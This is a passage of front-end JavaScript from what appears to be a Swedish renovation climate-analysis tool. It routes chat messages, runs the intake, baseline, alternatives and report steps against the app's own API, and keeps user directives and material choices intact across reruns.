  const wantsAdd = ADD_RE.test(text) && (state.step === 'alternatives_done' || state.step === 'report_done');

  const steersHard = steersHardWords(text) && text.indexOf('?') === -1 && !!state.project && !isFollowup()
    && ['intake_done', 'baseline_done', 'alternatives_done', 'report_done'].indexOf(state.step) !== -1;

  // Orchestration increment 1: route advisory questions to a server-side answer
  // before the flow switch. This is the missing "question" branch — without it a
  // question in `idle` falls through to runIntake and crashes the intake parser.
  // Skip the router for messages the regexes already classify reliably: advance
  // commands ("kör vidare") and corrections ("byt golvet"). Corrections have a
  // working regex-gated mutation path; letting the LLM router reclassify one as
  // advisory would silently drop the edit (advisory mutates nothing). So the
  // router only fires on messages neither regex catches — exactly the pure
  // questions we want it for. Any routing error falls through (fail-safe).
  // While intake waits on the answer to its clarifying question, a message
  // without a question mark is that answer. In intake_done the router decides,
  // told which questions the confirm message asked (pendingQuestions): there a
  // "Tack" must not start a new intake round. Matilda's "Det finns problem med
  // ljudöverföring till närliggande rum" went to the advisory branch on
  // 2026-09-30 because the router never saw the question it answered.
  const answersIntake = !!state.pendingIntake && (state.step === 'idle' || !!state.pendingIntake.question)
    && text.indexOf('?') === -1;
  if (!wantsAdvance && !wantsCorrection && !wantsAdd && !steersHard && !answersIntake && !answersAlternatives) {
    try {
      const routed = await routeMessage(text);
      // No setLoading: the indicator belongs to the analysis now on screen.
      if (lateReply(epoch)) return;
      if (routed && routed.intent === 'advisory_question') {
        userEntry.role = 'user';
        // In Chatt the answer itself went on the sheet, and the reply says where.
        if (routed.state_updates) applyAgentStateUpdates(routed.state_updates);
        addReply(routed.reply);  // saves both entries
        setLoading(false);
        return;
      }
    } catch (e) {
      // Router unavailable — proceed with the existing flow rather than block.
    }
  }
  // A router that failed after a switch lands here too, and the step of the
  // analysis now on screen would take this message.
  if (lateReply(epoch)) return;

  // The answer to a question a correction asked back. The project stayed (see
  // runIntake), so this goes on as the correction would have.
  if (answersIntake && state.project && state.step !== 'idle') {
    const before = state.step;
    addMsg('Uppdaterar projektbeskrivning...', 'system');
    await correctionIntake(text, [state.pendingIntake.question]);
    if (before !== 'intake_done' && epoch === analysisEpoch && state.step === 'intake_done') {
      messageTaken();
      await runBaseline();
      if (before === 'report_done' && epoch === analysisEpoch && state.step === 'baseline_done') {
        await runAlternatives();
      }
    }
    return;
  }

  switch (state.step) {
    case 'idle':
      if (state.pendingIntake) {
        const p = state.pendingIntake;
        const log = p.log.concat([p.question ? {q: p.question, a: text} : {a: text}]);
        await runIntake(renderIntakeLog(log) + renderFound(p.found), {log, found: p.found});
      } else {
        await runIntake(text, {log: [{a: text}], found: []});
      }
      break;
    case 'intake_done':
      if (wantsAdvance) {
        setLoading(false);
        confirmStep();
      } else {
        addMsg('Uppdaterar projektbeskrivning...', 'system');
        await correctionIntake(text, shownQuestions(state.project));
      }
      break;
    case 'baseline_done':
      if (wantsAdvance) {
        setLoading(false);
        confirmStep();
      } else if (steersHard) {
        await runChat(text, userEntry);
      } else if (wantsCorrection) {
        // Re-run intake with correction, then auto-trigger baseline
        addMsg('Uppdaterar projektet och r\u00e4knar om baslinjen...', 'system');
        await correctionIntake(text);
        if (epoch === analysisEpoch && state.step === 'intake_done') {
          messageTaken();
          await runBaseline();
        }
      } else {
        await runChat(text, userEntry);
      }
      break;
    case 'alternatives_done':
      if (wantsAdd) {
        // Before the advance: "lägg till krokar innan vi går vidare" is an add.
        await runChat(text, userEntry);
      } else if (wantsAdvance) {
        // No choice on a component is no reason to stop: it counts as
        // conventional, and the report says so (testgruppen 2026-10-12).
        setLoading(false);
        generateReport();
      } else if (answersAlternatives || steersHard) {
        await runChat(text, userEntry);
      } else if (wantsCorrection) {
        // Re-run alternatives with user feedback
        addMsg('G\u00f6r om alternativs\u00f6kningen med dina kommentarer...', 'system');
        await runAlternatives(text);
      } else {
        await runChat(text, userEntry);
      }
      break;
    case 'report_done':
      if (wantsAdd || answersAlternatives || steersHard) {
        await runChat(text, userEntry);
      } else if (wantsCorrection) {
        // Re-run from intake with correction
        addMsg('G\u00f6r om analysen med dina kommentarer...', 'system');
        await correctionIntake(text);
        if (epoch === analysisEpoch && state.step === 'intake_done') {
          messageTaken();
          await runBaseline();
          if (epoch === analysisEpoch && state.step === 'baseline_done') {
            await runAlternatives();
          }
        }
      } else {
        await runChat(text, userEntry);
      }
      break;
    default:
      setLoading(false);
  }
}

// === Confirm step ===
function confirmStep() {
  // Synchronously, before anything async: browsers only honour a permission
  // request inside the user gesture that triggered it, and an await ends that
  // window. This is the click that starts the minutes-long work, so it is also
  // the moment where "säg till när du är klar" makes sense to her.
  maybeAskForNotifications();
  // Going on past a question a correction asked back drops the question, so a
  // later message is not taken as its answer.
  if (state.project && state.pendingIntake) state.pendingIntake = null;
  document.getElementById('confirmBarBtn').disabled = true;
  document.getElementById('confirmBarBtn').style.opacity = '0.5';
  if (state.step === 'intake_done') runBaseline();
  else if (state.step === 'baseline_done') runAlternatives();
  else if (state.step === 'alternatives_done') generateReport();
}

// === Pipeline: Intake ===
// `opts.log` is the intake log this call is built from, `opts.found` the
// components the round before had found (see intakeLogOf).
async function runIntake(desc, opts) {
  addMsg('Analyserar projektbeskrivning...', 'system');
  setProgressStep('planering');
  const epoch = analysisEpoch;
  const log = (opts && opts.log) || [{a: desc}];
  const found = (opts && opts.found) || [];
  // The name the user sees in the list. Intake only names a project it finds a
  // name for in the text, so a correction would otherwise drop a renamed one.
  const name = (state.project && state.project.name) || (state.pendingIntake && state.pendingIntake.name) || '';
  // A failed round keeps what the user just said, so "Kan du testa igen" retries
  // with it. Patrik's LSS answer was lost to a timeout on 2026-10-12, and the
  // round after asked for the target group again.
  const keepAnswer = () => {
    if (state.step === 'idle') state.pendingIntake = {log, found, name, question: ''};
  };
  try {
    const r = await authFetch('/api/intake', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({description: desc, attachments: attachmentRefs()})});
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) { keepAnswer(); addMsg('Fel: ' + d.error, 'system'); setLoading(false); return; }

    if (d.clarification_needed) {
      const nowFound = foundOf(d.components);
      state.pendingIntake = {log, found: nowFound.length ? nowFound : found, name, question: d.clarification_needed};
      if (state.project && state.step !== 'idle') {
        // A correction asked something back. The project, its baseline and the
        // step stay as they were until the answer comes: before, the whole
        // project was dropped and the chat started over from "Hittade hittills".
        addMsg(d.clarification_needed, 'bot');
        setLoading(false);
        return;
      }
      state.project = null;
      state.step = 'idle';
      if (d.components && d.components.length) {
        const list = d.components.map(c => '- ' + c.name).join('\n');
        addMsg('Hittade hittills:\n' + list, 'bot');
      }
      addMsg(d.clarification_needed, 'bot');
      setLoading(false);
      return;
    }

    state.pendingIntake = null;
    d.intake_log = log;
    // The user's own words, not the context string the call was built from.
    d.description = renderIntakeLog(log, true);
    if (name) d.name = name;
    state.project = d;
    state.baseline = null;
    state.alternatives = null;
    state.selections = {};
    state.reportMarkdown = null;
    forgetLlmContext();
    // Intake assigns fresh component IDs, so component-scoped directives keyed on
    // the old IDs are now orphans — drop them. Global directives are not ID-bound
    // and survive (e.g. "bara svenska tillverkare").
    _ensureDirectives();
    state.directives.byComponent = {};
    // Same reason, same fix for selection intent: it is keyed on component id.
    state.selectionIntent = {};
    // And for overrides, which are keyed the same way. A manual figure that
    // survived a re-intake would attach itself to whatever component happened to
    // get that id next, which is the one failure this feature must not have.
    state.overrides = {};
    // And what was registered as installed, keyed the same way. Re-running intake
    // on a project someone had already followed up is rare, but the failure it
    // would leave behind is a delivered quantity filed under the wrong component.
    state.as_built = {};
    state.followup = null;
    state.step = 'intake_done';
    notifyStepDone('intake', true);
    if (HAS_SUPABASE) { document.getElementById('projectName').textContent = d.name || d.building_type || 'Nytt projekt'; }
    scheduleAutoSave();

    enableTab('projekt');
    switchTab('projekt');
    // Disable later tabs if re-running
    ['baslinje','alternativ','rapport'].forEach(t => { const el = document.getElementById('tab-'+t); if(el) el.disabled = true; });

    const summary = intakeSummary(d);
    addConfirmMsg(summary.text, summary.btnLabel, summary.hint);
    setLoading(false);
  } catch(e) {
    if (lateReply(epoch)) return;
    keepAnswer();
    addMsg('Fel: ' + e.message, 'system'); setLoading(false);
  }
}

// === Pipeline: Baseline ===
// Remove any lingering recompute action-row buttons. Used when we start a
// fresh baseline/alternatives run so an orphaned "S\u00f6k nya alternativ" button
// (rendered from a stale state earlier) does not stay clickable after we have
// already cleared state.alternatives.
function clearActionRows() {
  document.querySelectorAll('.msg.action-row').forEach(el => el.remove());
}

async function runBaseline() {
  addMsg('Ber\u00e4knar baslinje (NollCO2)...', 'system');
  setProgressStep('baslinje');
  setLoading(true);
  clearActionRows();
  const epoch = analysisEpoch;
  try {
    const r = await authFetch('/api/baseline', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({project: state.project})});
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) {
      addMsg('Fel: ' + d.error, 'system');
      addConfirmMsg('Baslinjeberäkning misslyckades.', 'Försök igen \u2192', '');
      notifyStepDone('baseline', false);
      setLoading(false); return;
    }
    removeConfirmButtons();
    // Same as the scoped path: the binding cannot outlive an emptied
    // alternatives bag, but the intent carries to the next alternatives run
    // (increment 3). Recomputing a baseline should not cost you your choices.
    backfillIntent();
    state.baseline = d;
    state.alternatives = null;
    state.selections = {};
    state.reportMarkdown = null;
    state.step = 'baseline_done';
    notifyStepDone('baseline', true);
    scheduleAutoSave();

    enableTab('baslinje');
    switchTab('baslinje');
    ['alternativ','rapport'].forEach(t => { const el = document.getElementById('tab-'+t); if(el) el.disabled = true; });

    addConfirmMsg(baselineDoneMsg(), 'Bekr\u00e4fta och s\u00f6k alternativ \u2192',
                  'Skriv i chatten om du vill korrigera n\u00e5got.');
    setLoading(false);
  } catch(e) {
    if (lateReply(epoch)) return;
    addMsg('Fel: ' + e.message, 'system');
    addConfirmMsg('Baslinjeberäkning misslyckades.', 'Försök igen \u2192', '');
    notifyStepDone('baseline', false);
    setLoading(false);
  }
}

// === Orchestration increment 2: standing directives ===
// Directives are user instructions that shape alternatives ("tänk bredare",
// "bara svenska tillverkare"). They are stored durably and replayed into EVERY
// alternatives rerun for their scope, so a later rerun (triggered by anything)
// does not silently revert to defaults — the matsal bug.
function _ensureDirectives() {
  if (!state.directives) state.directives = {global: [], byComponent: {}};
  if (!state.directives.global) state.directives.global = [];
  if (!state.directives.byComponent) state.directives.byComponent = {};
}
// Record a new directive. Empty scopeCids = global; otherwise scoped per component.
// Returns true if it was newly added (vs already standing).
function addDirective(scopeCids, text) {
  text = (text || '').trim();
  if (!text) return false;
  _ensureDirectives();
  let added = false;
  if (!scopeCids || scopeCids.length === 0) {
    if (!state.directives.global.includes(text)) { state.directives.global.push(text); added = true; }
  } else {
    scopeCids.forEach(cid => {
      if (!state.directives.byComponent[cid]) state.directives.byComponent[cid] = [];
      if (!state.directives.byComponent[cid].includes(text)) { state.directives.byComponent[cid].push(text); added = true; }
    });
  }
  return added;
}
// Standing directives applicable to a rerun scope. Scoped rerun = global + that
// component's directives. Full rerun (empty scope) = GLOBAL ONLY: a component
// wish ("tänk bredare på golv") must never leak onto other components' prompts.
// Per-component directives still live in state and replay on that component's
// own next scoped rerun.
function directivesForScope(scopeCids) {
  _ensureDirectives();
  const out = state.directives.global.slice();
  if (scopeCids && scopeCids.length) {
    scopeCids.forEach(cid => (state.directives.byComponent[cid] || []).forEach(d => { if (!out.includes(d)) out.push(d); }));
  }
  return out;
}
// Persist newFeedback as a standing directive, then return the FULL standing set
// for this scope as a single user_feedback string. This is the replay: the alt
// search always sees every accumulated instruction, not just the latest one.
function effectiveFeedback(scopeCids, newFeedback) {
  if (newFeedback) addDirective(scopeCids, newFeedback);
  let all = directivesForScope(scopeCids);
  // Cap so a long session cannot bloat the alternatives prompt (server's chat
  // path caps at 500; this direct path had none). Always keep global directives;
  // fill remaining budget with the most recent scoped ones.
  const CAP = 800;
  if (all.join('; ').length > CAP) {
    const globals = state.directives.global.filter(d => all.includes(d));
    const rest = all.filter(d => !globals.includes(d));
    const kept = [];
    for (let i = rest.length - 1; i >= 0; i--) {
      if ([...globals, rest[i], ...kept].join('; ').length > CAP) break;
      kept.unshift(rest[i]);
    }
    all = [...globals, ...kept];
  }
  return all.length ? all.join('; ') : null;
}
// Drop directives for removed components so they cannot resurrect a deleted scope.
function pruneDirectives(removedCids) {
  _ensureDirectives();
  (removedCids || []).forEach(cid => { delete state.directives.byComponent[cid]; });
}

// === Orchestration increment 3: selection intent + status-based merge ===
// Same split the directives got: what the user chose is durable, what it points
// at right now is derived. A rerun replaces the alternatives bag for a
// component, and the old code dropped the selection whenever that happened —
// even when the rerun was a superset and the chosen alternative was still in
// the list. Intent lives in state.selectionIntent and survives the gaps
// (baseline rerun, empty alternatives); the binding in state.selections is
// recomputed after every merge by reconcileSelections().
function _ensureIntent() {
  if (!state.selectionIntent) state.selectionIntent = {};
}

// The model rewrites product names between runs — an en dash was enough to
// break matching in PR #557. Normalise dashes, symbols, spacing and case.
// Cosmetics only: see reconcileSelections for why this stops short of fuzzy.
function normAltName(name) {
  return String(name === undefined || name === null ? '' : name)
    .replace(/[‐-―]/g, '-')
    .replace(/[®™©]/g, '')
    .replace(/\s+/g, ' ')
    .trim()
    .toLowerCase();
}

// Record a choice as intent. Called wherever a selection is written, so the two
// never drift apart.
function rememberIntent(cid, componentName, altName, picks) {
  _ensureIntent();
  const intent = {componentName: componentName, altName: altName};
  // A combination is remembered as its parts, each with the quantity the user
  // gave it, so a rerun that returns the same listings rebuilds the same split.
  if (Array.isArray(picks) && picks.length > 1) {
    intent.picks = picks.map(p => ({altName: p.name, quantity: p.quantity}));
  }
  state.selectionIntent[cid] = intent;
}

// Adopt intent for any selection that has none — loaded analyses saved before
// increment 3, and paths that write state.selections wholesale (the chat agent).
function backfillIntent() {
  _ensureIntent();
  Object.keys(state.selections || {}).forEach(cid => {
    if (state.selectionIntent[cid]) return;
    const sel = state.selections[cid];
    if (sel && sel.selected_alternative) {
      rememberIntent(cid, sel.name, sel.selected_alternative.name, sel.selected_alternative.picks);
    }
  });
}

// The chat agent writes the selections bag wholesale, and what it wrote is the
// user's latest choice. backfillIntent only fills gaps, so an agent choice that
// replaced a combination left the old picks as intent and the next rerun rebuilt
// the combination over it. Overwrite intent wherever the written choice differs.
// A cid absent from the bag is left alone: the client sent that bag, so absence
// means an intent still waiting for its alternative, not a removal.
function adoptAgentSelections() {
  _ensureIntent();
  Object.keys(state.selections || {}).forEach(cid => {
    const sel = state.selections[cid];
    if (!sel || !sel.selected_alternative) return;
    const intent = state.selectionIntent[cid];
    const picks = sel.selected_alternative.picks;
    const pickCount = Array.isArray(picks) && picks.length > 1 ? picks.length : 0;
    const same = intent
      && normAltName(intent.altName) === normAltName(sel.selected_alternative.name)
      && (intent.picks ? intent.picks.length : 0) === pickCount;
    if (!same) rememberIntent(cid, sel.name, sel.selected_alternative.name, picks);
  });
}

// Intent dies with its component, nothing else.
function dropIntent(removedCids) {
  _ensureIntent();
  (removedCids || []).forEach(cid => { delete state.selectionIntent[cid]; });
}

// Build a fresh selection object for an intent, or null when the alternative is
// no longer on offer. Always reads the CURRENT numbers: a rerun can change kg
// and price, and carrying the old object forward would leave a stale figure in
// the summary and in the report — a quieter bug than the one being fixed.
function bindIntent(comp, altName, pickIntent, need) {
  if (!comp) return null;
  if (Array.isArray(pickIntent) && pickIntent.length > 1) {
    // Every part has to still be on offer. Rebinding half a combination would
    // put a split the user never made into the report.
    const names = pickIntent.map(p => p.altName);
    const found = names.every(n => (comp.alternatives || []).some(a => normAltName(a.name) === normAltName(n)));
    if (!found) return null;
    const total = (need > 0) ? need : pickIntent.reduce((s, p) => s + (Number(p.quantity) || 0), 0);
    const requested = {};
    pickIntent.slice(0, -1).forEach(p => { requested[normAltName(p.altName)] = Number(p.quantity); });
    return combinedSelection(comp, allocatePicks(comp, names, total, requested), total);
  }
  if (altName === 'Baslinje') return baselineSelection(comp, false);
  const want = normAltName(altName);
  const alt = (comp.alternatives || []).find(a => normAltName(a.name) === want);
  if (!alt) return null;
  return altSelection(comp, alt);
}

// The selection for "Baslinje": the conventional material, chosen or standing
// in because nothing was chosen. `byDefault` marks the second, so the summary
// and the report can say which components stand on the baseline by default
// (testgruppen 2026-10-12: a report needed a choice on every component, and an
// unchosen one counted as nothing at all).
//
// The source is the baseline row's own (Boverkets klimatdatabas, an EPD
// typvärde), never the method's name: until 2026-12-01 every baseline choice
// said "NollCO2", and the report went on to say Boverket and Environdec had not
// been used. The same rule as aggregate.baseline_source on the server, inlined
// so the function stands on its own.
function baselineSelection(comp, byDefault, st) {
  const holder = st || (typeof state !== 'undefined' ? state : null);
  const bl = holder && holder.baseline;
  const row = (bl && Array.isArray(bl.components))
    ? bl.components.find(b => b && b.component_id === comp.component_id) : null;
  const own = (row && typeof row.source === 'string') ? row.source.trim() : '';
  const source = (own && own !== 'NollCO2' && own !== 'N/A') ? own
    : 'Baslinjens referensvärde (källan sparades inte med analysen)';
  const alt = {name: 'Baslinje', co2e_kg: comp.baseline_co2e_kg,
    cost_sek: comp.baseline_cost_sek, source, alternative_type: 'baseline'};
  if (byDefault) alt.by_default = true;
  return {id: comp.component_id, name: comp.component_name, selected_alternative: alt,
    baseline_co2e_kg: comp.baseline_co2e_kg, baseline_cost_sek: comp.baseline_cost_sek};
}

// The selection for one alternative row. One shape for the row click and for
// the rebind after a rerun. available_quantity and price_basis travel so the
// report can state the stock assumption behind a reuse figure; a per-article
// reuse price travels in its own field, never as the component's cost, also
// for rows saved before 2026-09-30.
function altSelection(comp, alt) {
  return {id: comp.component_id, name: comp.component_name,
    selected_alternative: {name: alt.name, co2e_kg: alt.co2e_kg,
      cost_sek: articlePrice(alt) > 0 ? 0 : alt.cost_sek, article_price_sek: articlePrice(alt),
      source: alt.source,
      available_quantity: (alt.available_quantity === undefined ? null : alt.available_quantity),
      available_amount: (typeof alt.available_amount === 'number' ? alt.available_amount : null),
      price_basis: alt.price_basis || '', gwp_basis: alt.gwp_basis || '',
      alternative_type: alt.alternative_type || ''},
    baseline_co2e_kg: comp.baseline_co2e_kg, baseline_cost_sek: comp.baseline_cost_sek};
}

// A part the user said stays (existing_condition "behålls", DECISIONS 29) stands
// on its keep row until something else is chosen, not on the baseline: Daniel
// said his washbasins and toilets "ska återmonteras" and the report counted them
// as new (2026-12-14). Still a default, never written to state, so choosing
// another row or "Baslinje" works as before.
function keptRow(st, comp) {
  const pc = ((st.project && st.project.components) || []).find(p => p && p.id === comp.component_id);
  if (!pc || String(pc.existing_condition || '').trim().toLowerCase() !== 'behålls') return null;
  return (comp.alternatives || []).find(a => a && a.alternative_type === 'preserve'
    && typeof a.co2e_kg === 'number' && Number.isFinite(a.co2e_kg)) || null;
}
function keptSelection(comp, row) {
  const sel = altSelection(comp, row);
  sel.selected_alternative.kept_by_user = true;
  return sel;
}

// The selections the summary and the report count: every choice made, and the
// baseline for every component without one. Never written back to state, so a
// default never turns into a choice the user did not make.
function selectionsWithDefaults(st) {
  const out = Object.assign({}, st.selections || {});
  const has = id => Object.prototype.hasOwnProperty.call(out, id);
  const isFigure = v => typeof v === 'number' && Number.isFinite(v);
  const comps = (st.alternatives && Array.isArray(st.alternatives.components)) ? st.alternatives.components : [];
  comps.forEach(c => {
    if (has(c.component_id)) return;
    const kept = keptRow(st, c);
    if (kept) out[c.component_id] = keptSelection(c, kept);
    else if (isFigure(c.baseline_co2e_kg)) out[c.component_id] = baselineSelection(c, true, st);
  });
  // A component the alternatives never reached (its step failed, or it was
  // just added in the chat) stands on its baseline too, the same rule as the
  // server's fill_default_selections, so the cards and the report agree.
  const names = new Map(((st.project && st.project.components) || []).map(p => [p.id, p.name]));
  ((st.baseline && Array.isArray(st.baseline.components)) ? st.baseline.components : []).forEach(b => {
    if (!b || !names.has(b.component_id) || has(b.component_id) || !isFigure(b.co2e_kg)) return;
    out[b.component_id] = baselineSelection({component_id: b.component_id, component_name: names.get(b.component_id),
      baseline_co2e_kg: b.co2e_kg, baseline_cost_sek: isFigure(b.cost_sek) ? b.cost_sek : 0}, true, st);
  });
  return out;
}

// Undo a choice: the component goes back to standing on the baseline by
// default. The intent goes too, or the next rerun would rebind it.
function clearSelection(compId) {
  // Not while a run or an edit is out: its answer holds the selections as they
  // were sent and would bring the choice back (setCellsDisabled greys the button).
  if (cellsLocked()) return;
  if (!state.selections || !Object.prototype.hasOwnProperty.call(state.selections, compId)) return;
  delete state.selections[compId];
  if (state.selectionIntent) delete state.selectionIntent[compId];
  refreshResults();
  scheduleAutoSave();
}

// The one owner of "does this selection survive a rerun". Runs AFTER the
// alternatives merge, never before — the old order deleted the selection in the
// baseline step and left nothing for the alternatives step to pick back up.
// `cids` scopes it; empty/null means every component carrying intent.
// Matching is normalised-exact and deliberately not fuzzy: binding a choice to
// the WRONG product is worse than dropping it, because a dropped binding shows
// up in the UI and costs a click, while a wrong one travels into the report
// unseen. Same direction as #558 — rigged against false matches, not for cover.
// Returns {kept, lost} for the caller to report; mutates no DOM, so it can move
// into the server-side orchestrator later unchanged.
function reconcileSelections(cids) {
  _ensureIntent();
  if (!state.selections) state.selections = {};
  const comps = (state.alternatives && Array.isArray(state.alternatives.components))
    ? state.alternatives.components : [];
  const byId = new Map();
  const byName = new Map();
  comps.forEach(c => {
    byId.set(c.component_id, c);
    if (!byName.has(c.component_name)) byName.set(c.component_name, c);
  });
  const scope = (cids && cids.length) ? cids.slice() : Object.keys(state.selectionIntent);
  const kept = [], lost = [];
  scope.forEach(cid => {
    const intent = state.selectionIntent[cid];
    if (!intent) return;
    // A full rerun can hand the same component back under a fresh id, which is
    // why the original restore matched on name. Follow the name before
    // concluding the component is gone.
    const comp = byId.get(cid) || byName.get(intent.componentName);
    if (!comp) {
      // No alternatives for it yet. Drop the binding, keep the intent waiting.
      delete state.selections[cid];
      return;
    }
    let key = cid;
    if (comp.component_id !== cid) {
      key = comp.component_id;
      delete state.selections[cid];
      delete state.selectionIntent[cid];
      state.selectionIntent[key] = intent;
    }
    const pcNeed = ((state.project && state.project.components) || []).find(p => p.id === comp.component_id);
    const bound = bindIntent(comp, intent.altName, intent.picks, pcNeed ? Number(pcNeed.quantity) : 0);
    if (bound) {
      state.selections[key] = bound;
      kept.push(comp.component_name);
    } else {
      // Intent stays: if a later, broader rerun surfaces the same product, the
      // choice rebinds itself. That is what durable intent means.
      delete state.selections[key];
      lost.push({component: comp.component_name, alt: intent.altName});
    }
  });
  return {kept: kept, lost: lost};
}

// Say something only when a choice could NOT be carried over. Silence means it
// worked. Johanna's complaint was that the loss happened invisibly, so the loss
// is the part that has to speak.
function reportReconcile(res) {
  if (!res || !res.lost || !res.lost.length) return;
  res.lost.forEach(l => {
    addMsg('Ditt val "' + l.alt + '" för ' + l.component
      + ' finns inte kvar efter omkörningen. Välj ett nytt alternativ i resultatpanelen.', 'system');
  });
}

// === Pipeline: Alternatives ===
const ALTERNATIVES_DONE_MSG = 'Välj per komponent i resultatpanelen. En komponent du inte väljer för räknas som konventionellt. Skriv i chatten om du vill ha fler förslag eller lägga till en komponent.';
const ALTERNATIVES_SEARCH_MSG = 'Söker återbruk på Palats och nya produkter med lägre klimatpåverkan i EPD-katalogen, för varje komponent...';

async function runAlternatives(userFeedback) {
  // Selections made before intent tracking existed become intent now, so the
  // reconcile below has something to work from (increment 3).
  backfillIntent();

  // What the step does, said once, and a rail that only shows what happens:
  // one request searches both sources (Gunnar, 2026-10-12).
  addMsg(ALTERNATIVES_SEARCH_MSG, 'system');
  setProgressStep(['aterbruk', 'nyproduktion']);
  setLoading(true);
  clearActionRows();
  const epoch = analysisEpoch;
  try {
    const body = {project: state.project, baseline: state.baseline};
    // Full rerun: replay all standing directives (global + every component's).
    const fb = effectiveFeedback([], userFeedback);
    if (fb) body.user_feedback = fb;
    body.no_question_ids = settledComponentIds();
    const r = await authFetch('/api/alternatives', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body)});
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) {
      addMsg('Fel: ' + d.error, 'system');
      addConfirmMsg('S\u00f6kning av alternativ misslyckades.', 'F\u00f6rs\u00f6k igen \u2192', '');
      notifyStepDone('alternatives', false);
      setLoading(false); return;
    }
    removeConfirmButtons();
    state.alternatives = d;
    state.reportMarkdown = null;
    state.step = 'alternatives_done';
    notifyStepDone('alternatives', true);

    // Rebind choices against the new bag (increment 3). Replaces the bespoke
    // name-match restore this function used to own alone — the chat-driven
    // reruns below now go through the same rules, which is where the old
    // asymmetry lived: buttons kept your choice, chat threw it away.
    reportReconcile(reconcileSelections(null));
    scheduleAutoSave();
    setProgressStep('sammanstallning');

    enableTab('alternativ');
    switchTab('alternativ');
    document.getElementById('tab-rapport').disabled = true;

    const commentary = d.commentary || '';
    if (commentary) {
      addMsg(commentary, 'bot');
      addMsg(ALTERNATIVES_DONE_MSG, 'bot');
    } else {
      addMsg('Alternativ klara! ' + ALTERNATIVES_DONE_MSG, 'bot');
    }
    // Last, so the question is what the user sees when the step is done.
    const asks = alternativeQuestionsMsg(alternativeQuestions(d));
    if (asks) addMsg(asks, 'bot');
    setLoading(false);
  } catch(e) {
    if (lateReply(epoch)) return;
    addMsg('Fel: ' + e.message, 'system');
    addConfirmMsg('S\u00f6kning av alternativ misslyckades.', 'F\u00f6rs\u00f6k igen \u2192', '');
    notifyStepDone('alternatives', false);
    setLoading(false);
  }
}

// === Pipeline: Report ===
async function generateReport() {
  setProgressStep('uppfoljning');
  addMsg('Genererar rapport...', 'system');
  setLoading(true);
  const epoch = analysisEpoch;
  try {
    // Every component: the choices made, and the baseline, marked as standing
    // in by default, for each one without a choice.
    const sels = {components: Object.values(selectionsWithDefaults(state))};
    // The raw selections plus the overrides, not the overridden ones: the
    // server lays them on with the same function the report's appendix is
    // built from, so the totals and the list of manual figures cannot
    // disagree about which numbers were replaced. The baseline goes along so
    // the server can fill in a component the browser had no alternatives for,
    // and the report can name the material each default stands on.
    const r = await authFetch('/api/report', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({project: state.project, selections: sels, overrides: state.overrides, baseline: state.baseline, alternatives: state.alternatives})});
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) {
      addMsg('Fel: ' + d.error, 'system');
      addConfirmMsg('Rapportgenerering misslyckades.', 'Försök igen →', '');
      notifyStepDone('report', false);
      setLoading(false);
      return;
    }
    state.reportMarkdown = d.markdown;
    state.step = 'report_done';
    notifyStepDone('report', true);
    scheduleAutoSave();
    addMsg('Rapport klar!', 'bot');
    enableTab('rapport');
    switchTab('rapport');
    setLoading(false);
  } catch(e) {
    if (lateReply(epoch)) return;
    addMsg('Fel: ' + e.message, 'system');
    addConfirmMsg('Rapportgenerering misslyckades.', 'Försök igen →', '');
    notifyStepDone('report', false);
    setLoading(false);
  }
}

// The follow-up's own report. Written from the outcome table rather than from
// the plan, so it does not go through generateReport: that one refuses when no
// alternative has been chosen, which is the normal state of a project that was
// followed up without ever being planned in Aida.
async function generateFollowupReport() {
  addMsg('Skriver klimatredovisningen...', 'system');
  setLoading(true);
  const epoch = analysisEpoch;
  try {
    const r = await authFetch('/api/followup/report', {
      method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({project: state.project, baseline: state.baseline,
                            selections: state.selections, as_built: state.as_built,
                            alternatives: state.alternatives, overrides: state.overrides, property_ref: state.propertyRef || ''})});
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) { addMsg('Fel: ' + d.error, 'system'); setLoading(false); return; }
    state.reportMarkdown = d.markdown;
    scheduleAutoSave();
    // Deliberately not state.step = 'report_done'. The step machine describes
    // how far the six-step analysis has run, and a follow-up on a project that
    // was never analysed here has not run any of it. Writing the redovisning
    // would otherwise light up a progress bar for work nobody did.
    addMsg('Klimatredovisningen är klar. Den ligger under Klimatredovisning här till höger.', 'bot');
    refreshResults();
    recordFollowupFacts();
    setLoading(false);
  } catch(e) {
    if (lateReply(epoch)) return;
    addMsg('Fel: ' + e.message, 'system');
    setLoading(false);
  }
}

// What the follow-up learned: estimated against actual, per component and field.
// Written when the redovisning is, because that is the point at which the numbers
// stop moving.
//
// Deliberately silent, in both directions. It is bookkeeping for a decision two
// years out (§12.6: nothing here feeds back into pricing yet), so a failure must
// not land on top of a document the user just successfully produced, and a
// success is not news either.
async function recordFollowupFacts() {
  if (!HAS_SUPABASE || !currentUser || !currentAnalysisId) return;
  try {
    await authFetch('/api/followup/facts', {
      method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({analysis_id: currentAnalysisId, project: state.project,
                            baseline: state.baseline, selections: state.selections,
                            alternatives: state.alternatives,
                            as_built: state.as_built, overrides: state.overrides})});
  } catch (e) {
    console.warn('uppföljningsfakta kunde inte sparas', e);
  }
}

// A notice in the chat that is shown but not stored. For things that concern
// this browser window rather than the analysis on screen: storing them would
// write the analysis just to carry the sentence.
function showNotice(text) {
  const d = document.createElement('div');
  d.className = 'msg system';
  d.textContent = text;
  document.getElementById('messages').appendChild(d);
  d.scrollIntoView({behavior: 'smooth'});
}

// True, after telling the user, when a reply arrives for an analysis the view
// has since left. See analysisEpoch. The caller returns without touching the
// state or the loading indicator: both belong to the analysis now on screen,
// and the switch already reset the indicator.
function lateReply(epoch) {
  if (epoch === analysisEpoch) return false;
  showNotice('Ett svar till projektet du lämnade kom efter att du bytt projekt och lades inte in, varken här eller där. Öppna det projektet och kör steget igen om du behöver resultatet.');
  return true;
}

// Orchestration increment 1: classify a message server-side, getting an advisory
// answer back in the same call when applicable. Mirrors runChat's body shape.
async function routeMessage(text) {
  const body = {
    message: text,
    history: llmHistory().slice(-10),
    project: state.project || null,
    baseline: state.baseline || null,
